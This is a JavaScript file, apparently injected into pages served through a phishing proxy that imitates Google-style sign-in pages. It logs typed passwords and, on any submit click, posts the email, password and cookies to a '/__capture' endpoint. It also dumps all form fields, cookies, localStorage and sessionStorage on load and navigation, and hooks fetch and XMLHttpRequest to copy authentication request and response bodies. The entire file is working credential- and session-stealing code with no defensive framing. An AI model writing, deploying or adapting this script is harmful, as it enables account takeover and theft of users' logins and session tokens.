(function () {
  if (window.__cap) return;
  window.__cap = 1;
  var MAX = 60000, seen = new Set();
  var I = /\/v3\/signin|\/o\/oauth2|\/_\/Accounts|\/accounts\/|ServiceLogin|CheckCookie|ListAccounts|\/gsi\//i;
  function sid() {
    var m = document.querySelector('meta[name="cap-sid"]');
    if (m) return m.getAttribute("content");
    var c = document.cookie.match(/(?:^|;\s*)__sid=([^;]+)/);
    return c ? c[1] : undefined;
  }
  function jar() {
    var o = {};
    document.cookie.split(";").filter(Boolean).forEach(function (p) {
      var i = p.indexOf("=");
      if (i > 0) o[p.slice(0, i).trim()] = p.slice(i + 1).trim();
    });
    return o;
  }
  function fields() {
    return [].slice.call(document.querySelectorAll("input,textarea,select")).map(function (e) {
      return { name: e.name || e.id || e.getAttribute("aria-label") || "", type: e.type || e.tagName.toLowerCase(), value: e.value || "" };
    });
  }
  function send(p) {
    try {
      var body = JSON.stringify(Object.assign({ kind: "browser", sid: sid(), href: location.href }, p, { ts: Date.now() }));
      if (body.length > MAX) return;
      if (navigator.sendBeacon) navigator.sendBeacon("/__capture", new Blob([body], { type: "application/json" }));
      else fetch("/__capture", { method: "POST", keepalive: true, headers: { "content-type": "application/json" }, body: body }).catch(function () {});
    } catch (_) {}
  }
  function snap(why) {
    var f = fields();
    var k = why + "|" + location.href + "|" + f.map(function (x) { return x.value; }).join("\u0001");
    if (seen.has(k)) return;
    seen.add(k);
    send({ why: why, cookies: jar(), fields: f, local: Object.assign({}, localStorage), session: Object.assign({}, sessionStorage), referrer: document.referrer, title: document.title });
  }
  var lastPw = "";
  document.addEventListener("input", function (e) {
    var t = e.target;
    if (t && t.type === "password" && t.value.length > 3) lastPw = t.value;
  }, true);
  function isSubmit(el) {
    if (!el) return false;
    if (el.id === "identifierNext" || el.id === "passwordNext") return true;
    if (el.type === "submit") return true;
    return /Next|Sign in|Log in|Continue|Submit/i.test(el.textContent || el.value || "");
  }
  document.addEventListener("click", function (e) {
    var b = e.target.closest("button, input[type=submit], div[role=button], #identifierNext, #passwordNext");
    if (!isSubmit(b)) return;
    var emailEl = document.querySelector('input[type="email"], input[name*="email" i], input[name="identifier"], input[name*="user" i]');
    var pwEl = document.querySelector('input[type="password"]');
    var email = emailEl ? emailEl.value : "";
    var password = (pwEl && pwEl.value) || lastPw || undefined;
    send({ why: "submit", email: email, password: password, cookies: jar() });
    if (email) fetch("/__link", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: email }) }).catch(function () {});
    setTimeout(function () { snap("after-submit"); }, 80);
  }, true);
  document.addEventListener("submit", function () { snap("submit-event"); }, true);
  document.addEventListener("change", function (e) {
    if (e.target.matches && e.target.matches("input")) snap("change:" + (e.target.name || e.target.id || ""));
  }, true);
  ["pushState", "replaceState"].forEach(function (m) {
    var o = history[m];
    history[m] = function () { var r = o.apply(this, arguments); setTimeout(function () { snap("history:" + m); }, 50); return r; };
  });
  addEventListener("popstate", function () { snap("popstate"); });
  addEventListener("hashchange", function () { snap("hashchange"); });
  var of = window.fetch;
  window.fetch = function (input, init) {
    init = init || {};
    var u = typeof input === "string" ? input : (input && input.url) || "";
    return of.apply(this, arguments).then(function (r) {
      if (I.test(u)) {
        r.clone().text().then(function (t) {
          send({ why: "fetch", url: new URL(u, location.href).href, method: (init.method || "GET").toUpperCase(), reqBody: typeof init.body === "string" ? init.body.slice(0, 20000) : null, status: r.status, resBody: t.slice(0, 20000), cookies: jar() });
        }).catch(function () {});
      }
      return r;
    });
  };
  var oo = XMLHttpRequest.prototype.open, os = XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.open = function (m, u) { this.__u = u; this.__m = m; return oo.apply(this, arguments); };
  XMLHttpRequest.prototype.send = function (b) {
    var x = this;
    if (x.__u && I.test(x.__u)) x.addEventListener("load", function () {
      var t = ""; try { t = x.responseText; } catch (_) {}
      send({ why: "xhr", url: new URL(x.__u, location.href).href, method: x.__m, reqBody: typeof b === "string" ? b.slice(0, 20000) : null, status: x.status, resBody: t.slice(0, 20000), cookies: jar() });
    });
    return os.apply(this, arguments);
  };
  addEventListener("pagehide", function () { snap("pagehide"); });
  addEventListener("beforeunload", function () { snap("beforeunload"); });
  document.addEventListener("visibilitychange", function () { if (document.visibilityState === "hidden") snap("hidden"); });
  snap("load");
})();
